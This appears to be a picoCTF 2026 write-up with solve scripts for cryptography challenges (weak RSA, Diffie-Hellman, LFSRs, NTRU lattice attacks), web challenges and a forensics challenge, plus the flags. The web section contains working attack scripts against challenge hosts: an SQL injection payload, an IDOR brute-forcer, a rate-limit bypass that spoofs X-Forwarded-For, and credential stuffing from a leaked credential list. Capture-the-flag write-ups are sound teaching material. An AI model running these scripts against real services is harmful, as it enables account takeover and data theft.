# Cryptography

## StegoRSA

Given file `image.jpg` and `flag.enc` so just try out whether hints under the image, then get the hex sequence following:
```python
2d2d2d2d2d424547494e2050524956415445204b45592d2d2d2d2d0a4d494945765149424144414e42676b71686b694739773042415145464141...
```
Convert this hex sequence into bytes:
```python
-----BEGIN PRIVATE KEY-----
MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQCtVf6CDwFYrEnH
k4R/8NMG0Sb8m6mVUy4y1LAX8nbYlJI6llRp0gvi1wRbsoDdmZ48oCFBd26rlc01
EXA3xrN/Fw4gcITyxtqNsgq2r2x2dAOuZW6MxI1948iLDE4VAR+H2U8iJiQq5z3Y
51tjaS+JlW/rvu/W3rdDbrkSXgju/wmmMNmIR6z7kzn5l/twq3mXJxkOZZLzs7Bt
hzrDlH/JgUhWr0gxfR2wdvwQft6QJ82iXadqzH4C5ZEVVO350aJUta7QPao4R+11
ZWjtln5mssQUEAaM6DjYbEM66Uy3iplESy2Nsx0Qnk+LmogEQcRhXSq00HgOeBMO
Z0VHZPLHAgMBAAECggEACG3dIY//PcOrFtR6pgodCQDUx4X+Wi+gWIJ1ScTVuLSI
4+Z5lmfLgi14ncjxcVVOF56l31wiep+fSgxeC6hTBEQnwLYYEQJQkIFu+fFP8fa0
Ux/Fn3zTcKLKFtDzXxwd32pW6c83BQsXu9uMWyo7UJJ+zdUMLsPH37SbtWPzRUP3
CBhTRrE7fpeKuCptCVUiq61lXfmNX4kBwYcAyC4wsA27kWlntzdLEnpxnVaAfOt1
jv/xxcf2x9Ua0y034/WiLJ09JViQDmm6yDBsJggOlKKV/D0aLelvOpHMtk1xXO3f
rLWJi54WrRBJJMBk0R3XIEWSaGScxQVPDvEPeHN6QQKBgQC1ETs0f4jxPXDMr9pg
iNs8qk7UqMxKECUKmZ5os3ne4EU06Mif+lNRNNZmNxOnFTKF860ByLVP0PQVZ7Xf
I7q/orc2OlFQS0P972j0WJRzG2PCSU+dKHwwhgKlZ8k1hA8VOI4WW6dbo4iZehJp
U3Zqt0gOvf39R875GcrvcNuN5wKBgQD1Ea17V+fs/zIlVtJ5RKgnp1tvvkkXUg5D
TgZbFbqmMWoNjcrvLI86Tq700ALjBgHaUkY7n9zRg84WNBWIrVJlhufrKhGCkqpb
KsyiVOQdEi7oLpcXIxFAoV79pVOv3x7ubnFSi1Ff+mHDeuBu5UZkBHlNSY6CrW6J
gjdpjqYYIQKBgFhMxuqbJ1U9+TxYpc5d70xuYXMjvjyAExBQSggVPmGKTTW4L96U
XP1FHylJwrPAipr4cm5kSsdZxy6JHRBshC3gVCiF2BGoIsg7cJt4dyyLNuMQjVq+
25FuSOwQ6PbIJ/LZWbFdkQgHgB4YgdILebwhFWrbDHnwAudHxMdv6iIRAoGALckD
tEuUFP8Ii1lRMT7We7IUryfJ2AWIjKKDJXlFyc7plWasR0r351jT7wD9yRRSPEuq
u3D+fFY3poZMj6ByCG3P3muZod9s3GN+n8VkaNoA0XgC2lu+2WhMqu68V9tDmCAi
I93LcjcBFNhcHdvP7te3Ie1gJqHoSOB/IcV42oECgYEAj7DgOtLsNeDJOZhVwG0H
gzPgcC2eY2Q5ugW5vObtrEXJrEyo188E1tEuDeLnOJZUbsDKdGcRTRjEAazfChfE
XG0xDG9TSv9sq3hz9IvESH4Tp8ccfoK8+ulqTCCvz5g6l90B2qOpF7/6J8DuMNxn
N/OwBNoNPzMla2CJmbCsbGc=
-----END PRIVATE KEY-----
```
Identify this is the public-private key, may be in the format of `".pem"` so just write it into file `"key.pem"` or use it directly. Having this information then just extract the modulo `n`, and the private key `d` if exists.

### Solve Script
```python
from Crypto.PublicKey import RSA
from Crypto.Util.number import long_to_bytes, bytes_to_long

sth = "2d2d2d2d2d424547494e2050524956415445204b45592d2d2d2d2d0a4d494945765149424144414e42676b71686b6947397730424151454641415343424b63776767536a41674541416f494241514374566636434477465972456e480a6b34522f384e4d47305362386d366d5655793479314c4158386e62596c4a49366c6c52703067766931775262736f44646d5a34386f434642643236726c6330310a4558413378724e2f46773467634954797874714e736771327232783264414f755a57364d784931393438694c4445345641522b48325538694a695171357a33590a3531746a61532b4a6c572f7276752f573372644462726b5358676a752f776d6d4d4e6d4952367a376b7a6e356c2f747771336d584a786b4f5a5a4c7a733742740a687a72446c482f4a67556857723067786652327764767751667436514a383269586164717a483443355a4556564f333530614a557461375150616f34522b31310a5a576a746c6e356d737351554541614d36446a5962454d363655793369706c455379324e737830516e6b2b4c6d6f674551635268585371303048674f65424d4f0a5a3056485a504c4841674d4241414543676745414347336449592f2f50634f724674523670676f64435144557834582b57692b6757494a3153635456754c53490a342b5a356c6d664c676931346e636a786356564f4635366c3331776965702b6653677865433668544245516e774c595945514a516b4946752b664650386661300a55782f466e337a54634b4c4b4674447a587877643332705736633833425173587539754d57796f37554a4a2b7a64554d4c735048333753627457507a525550330a43426854527245376670654b75437074435655697136316c58666d4e58346b427759634179433477734132376b576c6e747a644c456e70786e566141664f74310a6a762f78786366327839556130793033342f57694c4a30394a566951446d6d36794442734a67674f6c4b4b562f4430614c656c764f70484d746b3178584f33660a724c574a693534577252424a4a4d426b305233584945575361475363785156504476455065484e3651514b42675143314554733066346a785058444d723970670a694e7338716b3755714d784b4543554b6d5a356f73336e6534455530364d69662b6c4e524e4e5a6d4e784f6e46544b4638363042794c5650305051565a3758660a4937712f6f7263324f6c46515330503937326a30574a527a4732504353552b644b48777768674b6c5a386b31684138564f493457573664626f34695a65684a700a55335a717430674f766633395238373547637276634e754e35774b426751443145613137562b66732f7a496c56744a35524b676e70317476766b6b58556735440a54675a624662716d4d576f4e6a6372764c4938365471373030414c6a42674861556b59376e397a52673834574e42574972564a6c687566724b6847436b7170620a4b737969564f51644569376f4c706358497846416f56373970564f7633783775626e4653693146662b6d48446575427535555a6b42486c4e535936437257364a0a676a64706a71595949514b426746684d787571624a3155392b547859706335643730787559584d6a766a79414578425153676756506d474b545457344c3936550a5850314648796c4a7772504169707234636d356b5373645a7879364a4852427368433367564369463242476f49736737634a74346479794c4e754d516a56712b0a32354675534f7751365062494a2f4c5a576246646b516748674234596764494c656277684657726244486e7741756448784d647636694952416f47414c636b440a744575554650384969316c524d543757653749557279664a324157496a4b4b444a586c46796337706c5761735230723335316a543777443979525253504575710a7533442b66465933706f5a4d6a36427943473350336d755a6f64397333474e2b6e38566b614e6f4130586743326c752b3257684d71753638563974446d4341690a4939334c636a6342464e68634864765037746533496531674a71486f534f422f49635634326f4543675945416a3744674f744c734e65444a4f5a6856774730480a677a5067634332655932513575675735764f62747245584a7245796f313838453174457544654c6e4f4a5a556273444b6447635254526a4541617a66436866450a5847307844473954537639737133687a394976455348345470386363666f4b382b756c71544343767a3567366c39304232714f7046372f364a3844754d4e786e0a4e2f4f77424e6f4e507a4d6c6132434a6d6243736247633d0a2d2d2d2d2d454e442050524956415445204b45592d2d2d2d2d0a"
key = bytes.fromhex(sth).decode()
print(key)

private = RSA.import_key(key)
d = int(private.d)
n = int(private.n)

with open("flag.enc", "rb") as f:
    enc = bytes_to_long(f.read())

pt = pow(enc, d, n)
print(long_to_bytes(pt))
```

### FLAG
`picoCTF{rs4_k3y_1n_1mg_51611ab8}`

## Shared Secrets
Check for the code of the challenge $\rightarrow$ the author give $\braket{g,p,A,b}$, so just calculate the shared key $s \equiv A^b \pmod q$ and then decrypts the ciphertext
### Solve Script
```python
# from Crypto.Util.number import long_to_bytes

g = 2
p = 2446679304842267403903261424638695191543543507774999818596978578082983456498452621173991850171223659678925511911383466095731025632462080648780331532230378465525199714237404399536178171123172062629604465124284603814029617417176023056247595401180763313099733534107744242303713430098271374908915688916607811663834556519
A = 862422939115067914192700651276043434274373147037214152184085135733177420381110421334746838249136460921598314151059351064106082756768871288185918097008897857699312477752774190093910566976771703798558637461085185795959772853623677937752795382607265941247950142300276476844215866017207694724127897330711414528884699865
b = 179441385236892902713172352171903829494663627897925180405252254807924564944611480967228932287229192022782353336419031021778930462828769336934765450213016157866788329035364806651685545245352948937114558439400739397886120056245017687545251653085043713581753183815360623830804106147938029512226146895652104602308442422
enc = bytes.fromhex("ffe6ece0ccdbc9f4ebe7d0fcbcecfdbcfbd0b9ebeeebbfb6ecebf2")


shared = pow(A, b, p)
flag = bytes([x ^ (shared % 256) for x in enc])
print(flag)
```
### FLAG
`picoCTF{dh_s3cr3t_6dad09cd}`

## Timestamped Secrets

The author of this challenge uses the epoch timestamp as the key of AES. However, that value is given in `message.txt` so just use that key to decrypt.

### Solve Script
```python
from hashlib import sha256
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def solve():
    timestamp = 1770242619
    enc = bytes.fromhex("7e72f1ec54a37265e01f19b1582351f7d97304f2089d9bf489dfe8e85b8c1802")
    key = sha256(str(timestamp).encode()).digest()[:16]
    cipher = AES.new(key, AES.MODE_ECB)
    plaintext = cipher.decrypt(enc)
    try:
        flag = unpad(plaintext, 16)
        if b"picoCTF{" in flag:
            print(flag)
    except:
        print("Failed to decrypt ciphertext!")
        
if __name__ == "__main__":
    solve()
```

### FLAG
`picoCTF{sa3S_sEc9t_f5019bd4}`

## Small Trouble
Consider the value of $d$ (256 bits) as smaller than other parameters $\Braket{p,q,n}$ so use Owiener Attack to solve

### Solve Script
```python
import owiener
from Crypto.Util.number import *
n = 5594693087516809540399630533662256130165069234399367321216316625813041939300993769469967603569290419832603300499594108772793414518139869665356083286669649260446980521836343923879233640062756943840931863547930310945579712973265137792295790351161076685048473027951375342321268790017586922565818383182756032674465485490251320715340411385624938864566260868602337614069898840915970814299359393740587761535848189108678205178238800280288111230994607337322709256318074861115932027677894091130507029723017060154360297187479229724325679623356440638966942954291313437552982609848032044158878674696384027496524889634696452323607191723997392473
e = 1253741277266526276273737492341769420156287745742446683234137950307473941700753795420946118527838187324934980950852435452652395931456125106860289473635243147451566503774469323896054400225880927948949271325382686728252025525992064502049812510769890170584852893320391805480557992376841338269221082823514780592527932026224041016469532408356349643964521128610552886213674116475363116732306717431311560112424065793590597523162878957727018336437764277170504454532774662559560076329628335685182665402553483091574429654268002692354092642868885921538110973203434318377491643644652734769173448091279268078729903023902968710350828758115786949
c = 1575773147844095818115335246981689507608786190212845187250432450517265485011147541328871869339509244543151221056093233377208864758371954434810015700305579991328875661494910208600661149362933701275626110364421427594488043068010070893043333162678431541790213846097012150446212452859725911076627073141637069389589032187813548754572797526213109169925710036206244271861122294567316906395657015977496683800227620943713798410804779020204823690850145678294088525234958290370183071276300423260384932033932245873934561990566777751374865071948145184698603999279619026875789640532470724368003682471823004876010640755680214225037847875314158626

d = owiener.attack(e, n)
if d:
    flag = pow(c,d,n)
    print(long_to_bytes(flag))
else:
    print("Check again the attack")
```

### FLAG
`picoCTF{sm4ll_d_6ea2db76}`

## shift registers

Consider the `encrypt()`
```python
def encrypt_lfsr(pt_bytes):
    output = bytearray()
    lfsr = key & 0xFF
    for p in pt_bytes:
        lfsr = steplfsr(lfsr)
        ks = lfsr
        output.append(p ^ ks)
    return bytes_to_long(bytes(output))
```

At initial, key is generated by 126 random bytes, but just the last byte is used as the seed of the register, so brute-force for that seed then key is found out (using some known states by taking the XOR with the prefix `picoCTF{`)

### Finding key script
```python
def find_seed(known_ks):
    for s in range(256):
        state = s
        match = True
        for k in known_ks:
            state = steplfsr(state)
            if state != k:
                match = False
                break
        if match:
            return s
    return None
```

### Solve for FLAG
```python
enc = bytes.fromhex("21c1b705764e4bfdafd01e0bfdbc38d5eadf92991cdd347064e37444e517d661cea9")
prefix = b"picoCTF{"
known = [x^y for x,y in zip(enc,prefix)]
seed = find_seed(known)
if seed:
    state = seed
    flag = bytearray()
    for b in enc:
        state = steplfsr(state)
        flag.append(b ^ state)
    print(flag)
else:
    print("Check again!")
```

### FLAG
`picoCTF{l1n3ar_f33dback_sh1ft_r3g}`

## Related Messages
Given $M_{1}, M_{2}$, where $M_{1} = M_{2} + \Delta$. Encrypt $M_{1}, M_{2}$, we have 2 encrypted equations have the same root - $M_{2}$. So take `GCD()` between that 2 equations to find out $M_{2}$

### Solve Script
```python
from Crypto.Util.number import long_to_bytes
from sage.all import *

"""
Reference: https://github.com/rkm0959/Implementations/blob/main/Half_GCD/code.sage
"""

def HGCD(a, b):
    if 2 * b.degree() <= a.degree() or a.degree() == 1:
        return 1, 0, 0, 1
    m = a.degree() // 2
    a_top, a_bot = a.quo_rem(x**m)
    b_top, b_bot = b.quo_rem(x**m)
    R00, R01, R10, R11 = HGCD(a_top, b_top)
    c = R00 * a + R01 * b
    d = R10 * a + R11 * b
    q, e = c.quo_rem(d)
    d_top, d_bot = d.quo_rem(x**(m // 2))
    e_top, e_bot = e.quo_rem(x**(m // 2))
    S00, S01, S10, S11 = HGCD(d_top, e_top)
    RET00 = S01 * R00 + (S00 - q * S01) * R10
    RET01 = S01 * R01 + (S00 - q * S01) * R11
    RET10 = S11 * R00 + (S10 - q * S11) * R10
    RET11 = S11 * R01 + (S10 - q * S11) * R11
    return RET00, RET01, RET10, RET11
    
def GCD(a, b):
    print(a.degree(), b.degree())
    q, r = a.quo_rem(b)
    if r == 0:
        return b
    R00, R01, R10, R11 = HGCD(a, b)
    c = R00 * a + R01 * b
    d = R10 * a + R11 * b
    if d == 0:
        return c.monic()
    q, r = c.quo_rem(d)
    if r == 0:
        return d
    return GCD(d, r)

c1 = 3486364849772584627692611749053367200656673358261596068549224442954489368512244047032432842601611650021333218776410522726164792063436874469202000304563253268152374424792827960027328885841727753251809392141585739745846369791063025294100126955644910200403110681150821499366083662061254649865214441429600114378725559898580136692467180690994656443588872905046189428367989340123522629103558929469463071363053880181844717260809141934586548192492448820075030490705363082025344843861901475648208157572346004443100461870519699021342998731173352225724445397168276113254405106732294978648428026500248591322675321980719576323749
c2 = 201982790559548563915678784397933493721879152787419243871599124287434576744055997870874349538398878336345269929647585648144070475012256331468688792105087899416655051702630953882466457932737483198442642588375981620937494661378586614008496182135571457352400128892078765628319466855732569272509655562943410536265866312968101366413636251672211633011159836642751480632253423529271185888171036917413867011031963618529122680143291205470937752671602494831117301480813590683791618751348224964277861127486155552153012612562009905595646626759034581358425916638671884927506025703373056113307665093346439014722219878575598308124
coeff = -3
n = 17334845546772507565250479697360218105827285681719530148909779921509619103084219698006014339278818598859177686131922807448182102049966121282308256054696565796008642900453901629937223685292142986689576464581496406676552201407729209985216274086331582917892470955265888718120511814944341755263650688063926284195007148056359887333784052944201212155189546062807573959105963160320187551755272391293705288576724811668369745107148481856135696249862795476376097454818009481550162364943945249601744881676746859305855091288055082626399929893610275614840617858985993338556889612804266896309310999363054134373435198031731045253881
e = 0x11

x = PolynomialRing(Zmod(n), 'x').gen()
f = x**e - c1
g = (x + 3)**e - c2
sol = GCD(f,g)
sol = sol.monic()
flag = int(-sol[0] + 3)
print(long_to_bytes(flag))
```

### FLAG
`picoCTF{m3ssage_w1th_typ0}`

## ClusterRSA

```
n = 8749002899132047699790752490331099938058737706735201354674975134719667510377522805717156720453193651
```

With this value of $n$, expect to factorize this value. Try factorize $n$ by tool `factordb`, then get:
```
p = 9671406556917033397931773
q = 9671406556917033398314601
y = 9671406556917033398439721
z = 9671406556917033398454847
```

### Solve Script
``` python
p = 9671406556917033397931773
q = 9671406556917033398314601
y = 9671406556917033398439721
z = 9671406556917033398454847

n = 8749002899132047699790752490331099938058737706735201354674975134719667510377522805717156720453193651
e = 65537
ct = 6922480675050049607722767919273094265169824930313752450528383444577397545413062855020890103021658446

phi = (p-1)*(q-1)*(y-1)*(z-1)
d = pow(e, -1, phi)
flag = pow(ct, d, n)
print(long_to_bytes(flag))
```

### FLAG
`picoCTF{mul71_rsa_ad5b9cb0}`

## Not TRUe
**Reference:** https://www.ntru.org/f/hps98.pdf

Find out this challenge is about NTRU cryptosystem. Based on the reference, I got the latticed-based attack on the private key. This attack works because the parameter $N = 48$ is smaller than the moderate security ($N = 107$) and the target vector $\Braket{f,pg}$ is still in lattice $(p = 3)$.

Build lattice:
```python
N = 48
p = 3
q = 509

x = PolynomialRing(ZZ, 'x').gen()
R_modq = PolynomialRing(Integers(q), 'x').quotient(x**N - 1, 'xbar')
R_modp = PolynomialRing(Integers(p), 'x').quotient(x**N - 1, 'xbar')

I = identity_matrix(ZZ, N) 
Q = q * I
H = Matrix(ZZ, N, N, lambda i, j: h[(j - i) % N])

L = block_matrix(
    [I, H],
    [0, Q]
)
```

Solve script:
```python
R = L.LLL()

f_list = None
for row in R:
    potential_f = list(row[:N])
    if all(val in [-1, 0, 1] for val in potential_f):
        f_list = potential_f
        break

if not f_list:
    print("Not found f")
    exit()

f_poly = R_modq(f_list)
f_poly_p = R_modp(f_list)
Fp = f_poly_p**-1

binary_str = ""

for c_arr in ct:
    c_poly = R_modq(c_arr)
    a_modq = f_poly * c_poly
    
    a_centered = []
    for coeff in a_modq.list():
        c_val = int(coeff)
        if c_val > q // 2:
            c_val -= q
        a_centered.append(c_val)
    
    a_centered += [0] * (N - len(a_centered))
    
    a_poly = R(a_centered)
    m_poly = Fp * R_modp(a_poly)
    
    m_list = [int(coeff) for coeff in m_poly.list()]
    binary_str += "".join(str(bit) for bit in m_list)

chars = [chr(int(binary_str[i:i+8], 2)) for i in range(0, len(binary_str), 8)]
flag = "".join(chars)
print(flag)
```

### FLAG
```
picoCTF{th4ts_s0_N0t_TRU3_7e1dfd08}
```

## cryptomaze
This challenge is about LFSR. The AES key is derived from this LFSR with the given initial state. Then loop for 128-bits and find out key

Solve script:
```python
from Crypto.Cipher import AES
from Crypto.Util.number import long_to_bytes

current = [...]
enc = bytes.fromhex("...")
taps = [63, 61, 60, 58]
key = 0
for _ in range(128):
    out = current[0]
    key = (key << 1) | out
    
    tmp = 0
    for i in taps:
        tmp ^= current[i]
    current = current[1:] + [tmp]


key = long_to_bytes(key)
cipher = AES.new(key, AES.MODE_ECB)
try:
    flag = cipher.decrypt(enc)
    print(flag.decode())
except:
    print("Check again for the key value")
```

### FLAG
```picoCTF{scr8mbledt_flvg_35821959}```

## Black Cobra Pepper

**Reference: ** https://wrth.medium.com/cracking-aes-without-any-one-of-its-operations-c42cdfc0452f

From the source of the challenge, identify the problem through 
```python
def sub_bytes(state):
    return state
```
That means, this AES implementation misses the step of "SubBytes", so it becomes the linear AES. From the references, have the POC to solve this problem and the challenge gives the known plaintext with the ciphertext, then key is recovered.

```python
# ... The definition of matrix S and M can be read from the reference

R = M*S
A = S*(R**9) # sorry for the inconsistency in the variable name, this is supposed to be SA^9 that I talked about

ct2 = bytes2mat(bytes.fromhex("d7481d89f1aaf5a857f56edd2ae8994c")).transpose()
p2 = bytes2mat(bytes.fromhex("72616e646f6d64617461313131313131")).transpose()

ct = bytes.fromhex("8c7d66558130eb5796d131beb43c9934")

K = ct2 - A*p2
recovered_plaintext = mat2bytes((A.inverse() * (bytes2mat(ct).transpose() - K)).transpose())
print(recovered_plaintext)
```
### FLAG
```picoCTF{spi1cy!}```

## Secure Dot Product
To solve this challenge, we need to find 32 equations (size of key is 32 bytes) to perform the system of equations and solve for the key. Another condition is make sure that those are independent equations, then I just search for the given vector whose length is 5 then from that can build more 27 equations, which satisfies the aforementioned condition. There is a "check" point at hash value, which is built by following:
```python
def hash_vector(self, vector):
        vector_encoding = vector[1:-1].encode('latin-1')
        return hashlib.sha512(self.salt + vector_encoding).digest().hex()

while True:
            print("========================================================")
            vector_input = input("Enter your vector: ")
            vector_input = vector_input.encode().decode('unicode_escape')
            vector = self.parse_vector(vector_input)
            vector_hash = self.hash_vector(vector_input)

            if not vector:
                print("Invalid vector! Please enter your vector as a list of ints.")
                continue

            input_hash = input("Enter its salted hash: ")
            
            if not vector_hash == input_hash:
                print("Untrusted vector detected!")
                break

            dot_product = self.dot_product(vector)

            print("The computed dot product is: " + str(dot_product))
```
The hash function is built with `sha512` with the formation of input $(\text{salted } || \text{ message})$. With this, Length Extension Attack will work, so I search for the tool `hlextend` to bypass this point

From that path, first I try to build the system of equations:
```python
vList = []
    for _ in range(5):
        line = conn.recvline().strip().decode()
        vList.append(ast.literal_eval(line))
    
    vList_sorted = sorted([(v, h, str(v)[1:-1]) for v, h in vList], key=lambda x: len(x[0]))
    shortest_v, shortest_h, shortest_msg = vList_sorted[0]
    L_min = len(shortest_v)
    
    if L_min > 5:
        conn.close()
        return False

    dot_result = []
    vectors = []

    for v, h in vList:
        conn.sendlineafter(b"Enter your vector: ", str(v).encode())
        conn.sendlineafter(b"Enter its salted hash: ", h.encode())
        line = conn.recvline().split(b":")[1].strip().decode()
        dot_result.append(int(line))
        real_v = [abs(x) for x in v]
        padded_v = real_v if len(real_v) == 32 else real_v + [0]*(32 - len(real_v))
        vectors.append(padded_v)

    for i in range(1, 32 - L_min + 1):
        pad = [0] * (i - 1) + [1]
        pad_str = "," + ",".join(map(str, pad))
        
        sha = hlex.new('sha512')
        new_v = sha.extend(pad_str.encode(), shortest_msg.encode(), SALT_SIZE, shortest_h)
        new_h = sha.hexdigest()
        payload = b"[" + new_v + b"]"
        payload = payload.decode('latin-1').encode('unicode_escape')
        
        conn.sendlineafter(b"Enter your vector: ", payload)
        conn.sendlineafter(b"Enter its salted hash: ", new_h.encode())
        
        conn.recvuntil(b"The computed dot product is: ")
        dot = int(conn.recvline().strip())
        
        real_v = [abs(x) for x in shortest_v] + pad
        padded_real_v = real_v if len(real_v) == 32 else real_v + [0]*(32 - len(real_v))
        vectors.append(padded_real_v)
        dot_result.append(dot)
```

After everything is build, just solve for the key and decrypt the ciphertext:
```python
V = Matrix(QQ, vectors)
D = vector(QQ, dot_result)
try:
    K = V.solve_right(D)
    key = bytes([int(round(x)) for x in K])
    
    print(f"Found key: {key}")
    
    cipher = AES.new(key, AES.MODE_CBC, iv)
    pt = cipher.decrypt(ct)
    flag = unpad(pt, AES.block_size)
    print(f"Found FLAG: {flag}")
    return True
except:
    print("Check again the logic")
    return False
```

However, there is a case that the built system cannot be solved for the key because everything is just random. So if it fails, just repeat that process again

### FLAG
```bash
(sage) ┌──(mq㉿mqngyn)-[~/pico2026/crypto/dot]
└─$ sage solve.py
[+] Opening connection to lonely-island.picoctf.net on port 52164: Done
[*] Closed connection to lonely-island.picoctf.net port 52164
[+] Opening connection to lonely-island.picoctf.net on port 52164: Done
[*] Closed connection to lonely-island.picoctf.net port 52164
Found key: b'\x1d\xbb\xec\xc3e7\xd5\x9b\x9dG\x97\x1dc\xcer\xe8\x02\x9f\xc3z@\xe0(\xed`\xc4\xb7\x00\x01H\xd3C'
Found FLAG: b'picoCTF{n0t_so_s3cure_.x_w1th_sh@512_190c9998}'
```

## MSS-Advanced
Given 20 equations with 30 unknown coefficients, identify the problem is Hidden Number Problem (HNP) because the unknown coefficients (256-bits) are smaller than modulo $p$ (1024-bits), so use lattice to solve. 
Define the equation:
$$
    f(x) = a_{0} + a_{1}x^{1} + ... + a_{29}x^{29} \equiv y \pmod{p} 
$$

Build Lattice:
```python
p = ...
pairs = ...
enc_flag = ...
n = 30 # The number of unknown coefficients
m = 20 # The number of given equations

A_elements = []
for i in range(n):
    row = []
    for j in range(m):
        x, y = pairs[j]
        row.append(-(pow(x, i, p))) 
    A_elements.append(row)
A = Matrix(ZZ, A_elements)
C_elements = [[pairs[j][1] for j in range(m)]]
C_mat = Matrix(ZZ, C_elements)
P_mat = p * identity_matrix(m)
L = block_matrix([
    [A,   identity_matrix(n), 0],
    [C_mat, 0,                  1],
    [P_mat, 0,                  0]
])
```

Solve Script:
```python
W_diag = [2**512] * m + [1] * n + [2**256]
W = diagonal_matrix(ZZ, W_diag)
L = L * W
L = L.LLL()
L = L / W

for row in L:
    if row[-1] == -1:
        row = -row
        if list(row[:m]) == [0] * m:
            coeffs = list(row[m : m+n])
        
            master_key_int = int(coeffs[-1])
            MASTER_KEY = long_to_bytes(master_key_int)
            print(f"MASTER_KEY: {MASTER_KEY.hex()}")
            
            iv = bytes.fromhex(enc_flag[0])
            ct = bytes.fromhex(enc_flag[1])
            cipher = AES.new(MASTER_KEY, AES.MODE_CBC, iv)
            flag = unpad(cipher.decrypt(ct), 16)
            print(flag)
            break
```

### FLAG
```picoCTF{MSS_Advance_but_we_brought_it_back_and_made_it_harder!!!}```

# Web
## Old Sessions
After login, I get the information `Hey I found a strange page at /sessions`, go to that path and get admin session

Script Solve:
``` python
import requests

url = "http://dolphin-cove.picoctf.net:55284/"

cookies = {
    "session": "E3Nq5x04EmBghgqgwP6aqTYFSdm7pJKJqnaY0-s4mPI"
}

try:
    r = requests.get(url, cookies=cookies)
    print(r.text)
except:
    print("Connection Failed")

#picoCTF{s3t_s3ss10n_3xp1rat10n5_53a328ed}
```

## hashgate
After login, I get this path:
```http://crystal-peak.picoctf.net:63519/profile/user/e93028bdc1aacdfb3687181f2031765d```
From the hint, check for the ID hash, got `md5` hashing. Then try to brute for ID to get FLAG
```python
import requests
from hashlib import md5

URL = "http://crystal-peak.picoctf.net:59317/profile/user/"

for i in range(3001, 3021):
    print(f"Attemp Login ID: {i}")
    id_hash = md5(str(i).encode()).hexdigest()
    profile_url = URL + id_hash
    
    try:
        r = requests.get(profile_url)
        if "pico" in r.text.lower():
            print(f"Admin ID: {i}")
            print(r.text)
            break
    except Exception as e:
        print(f"Error at ID - {i}")
    
    # Welcome, admin! Here is the flag: picoCTF{id0r_unl0ck_69c48f4b}
```
## Fool The Lockout
In this challenge, it requires to bypass the Rate Limits of IP. So just track by a `count` variable for this, then if reaches the condition, new IP will be generated.

Solve Script:
``` python
import requests
import random

URL = "http://candy-mountain.picoctf.net:63363/login"

def gen_ip():
    return ".".join(map(str, (random.randint(0,255) for _ in range(4))))

with open("creds-dump.txt", "r") as f:
    count = 0
    ip = gen_ip()
    
    for line in f:
        username, password = line.strip().split(";")
        print(f"Attempt to Login with account: {username};{password}")
        
        if count % 10 == 0:
            ip = gen_ip()
        
        headers = {
            "X-Forwarded-For": ip
        }
        
        cred = {
            "username": username,
            "password": password
        }
        
        try:
            r = requests.post(URL, data=cred, headers=headers, allow_redirects=True)
            if "picoCTF{" in r.text or r.status_code == 302:
                print(f"Username: {username} | Password: {password}")
                print(r.text)
                break
            count += 1
        except Exception as e:
            print("Error!")

# picoCTF{f00l_7h4t_l1m1t3r_b56b614c}
```

## Secret Box
This challenge is about SQLi, this vulnerability is in this entry point:
```python
app.post('/secrets/create', authMiddleware, async (req, res) => {
	const userId = req.userId;
	if (!userId){
		// if user didn't login, redirect to index page
		res.clearCookie('auth_token');
		return res.redirect('/');
	}

	const content = req.body.content;
	const query = await db.raw(
		`INSERT INTO secrets(owner_id, content) VALUES ('${userId}', '${content}')` 
	);

	return res.redirect('/');
});
```
Get into `initdb.sql` to find out the tables and then inject with this command:
```python
payload = (
        f"'), ((SELECT id FROM users WHERE username='{username}'), (SELECT content FROM secrets WHERE owner_id = '{admin_id}'))--"
    )
```

Solve Script:
```python
import requests

URL = "http://candy-mountain.picoctf.net:64961/"
username = "mq"
password = "123"
admin_id = "e2a66f7d-2ce6-4861-b4aa-be8e069601cb"

s = requests.Session()
cred = {
    "username": username,
    "password": password
}
s.post(f"{URL}/signup", data=cred)
s.post(f"{URL}/login", data=cred)

payload = (
        f"'), ((SELECT id FROM users WHERE username='{username}'), (SELECT content FROM secrets WHERE owner_id = '{admin_id}'))--"
    )
exploit_data = {
    "content": payload
}

s.post(f"{URL}/secrets/create", data=exploit_data)
res = s.get(f"{URL}")
print(res.text)

# picoCTF{sq1_1nject10n_df0718d4}
```

## Credential Stuffing
Just brute-force ... 
```python
from pwn import *
from concurrent.futures import ThreadPoolExecutor
import time

HOST = "crystal-peak.picoctf.net"
PORT = 58476

def attempt_login(username:str, password:str):
    conn = None
    try:
        conn = remote(HOST, PORT, level='error', timeout=5)
    
        conn.recvuntil(b"Username: ")
        conn.sendline(username.encode())
        conn.recvuntil(b"Password: ")
        conn.sendline(password.encode())
        
        res = conn.recvrepeat(1).decode() 
        conn.close()
        
        if "picoCTF{" in res:
            print(f"\n[+] SUCCESS: {username};{password}")
            print(f"[!] FLAG: {res.strip()}")
            return True
        else:
            pass
            
    except Exception as e:
        if conn:
            conn.close()
    
    return False

creds = []
with open("creds-dump.txt", "r") as f:
    for line in f:
        cred = line.strip().split(";")
        if len(cred) == 2:
            creds.append(cred)

with ThreadPoolExecutor(max_workers=5) as executor:
    results = list(executor.map(lambda p: attempt_login(p[0], p[1]), creds))

if not any(results):
    print("Check again!")
    
# picoCTF{d0nt_r3u5e_cr3d3nt1als_204dfe14}
```

# Forensic
## Binary Digits
Give the file with contents binary, so try to read some at the beginning, then I have:
```python
>>> with open("digits.bin", "r") as f:
...      data = f.read()
...
>>> print(int(data[0:64],2).to_bytes((len(data[0:64]) + 7 )//8, byteorder = 'big'))
b'\xff\xd8\xff\xe0\x00\x10JF'
```

Search for that, I know this is `.jpg` file, so just recover it and get FLAG
```picoCTF{h1dd3n_1n_th3_b1n4ry_3d2e65ba}```

## disko4
Given file of a raw disk, I use `binwalk` to extract it. Then get
```bash
┌──(mq㉿mqngyn)-[~/pico2026/foren/disko4]
└─$ ls
disko-4.dd  _disko-4.dd.extracted

┌──(mq㉿mqngyn)-[~/pico2026/foren/disko4]
└─$ cd _disko-4.dd.extracted

┌──(mq㉿mqngyn)-[~/pico2026/foren/disko4/_disko-4.dd.extracted]
└─$ ls -la
total 95164
drwxr-xr-x 2 mq mq     4096 Mar 17 11:23 .
drwxr-xr-x 3 mq mq     4096 Mar 31 01:17 ..
-rw-r--r-- 1 mq mq   120923 Mar 17 11:23 1166A00
-rw-r--r-- 1 mq mq   485782 Mar 17 11:23 1170A00
-rw-r--r-- 1 mq mq      505 Mar 17 11:23 1276400
-rw-r--r-- 1 mq mq      108 Mar 17 11:23 1289E00
-rw-r--r-- 1 mq mq   689321 Mar 17 11:23 128A200
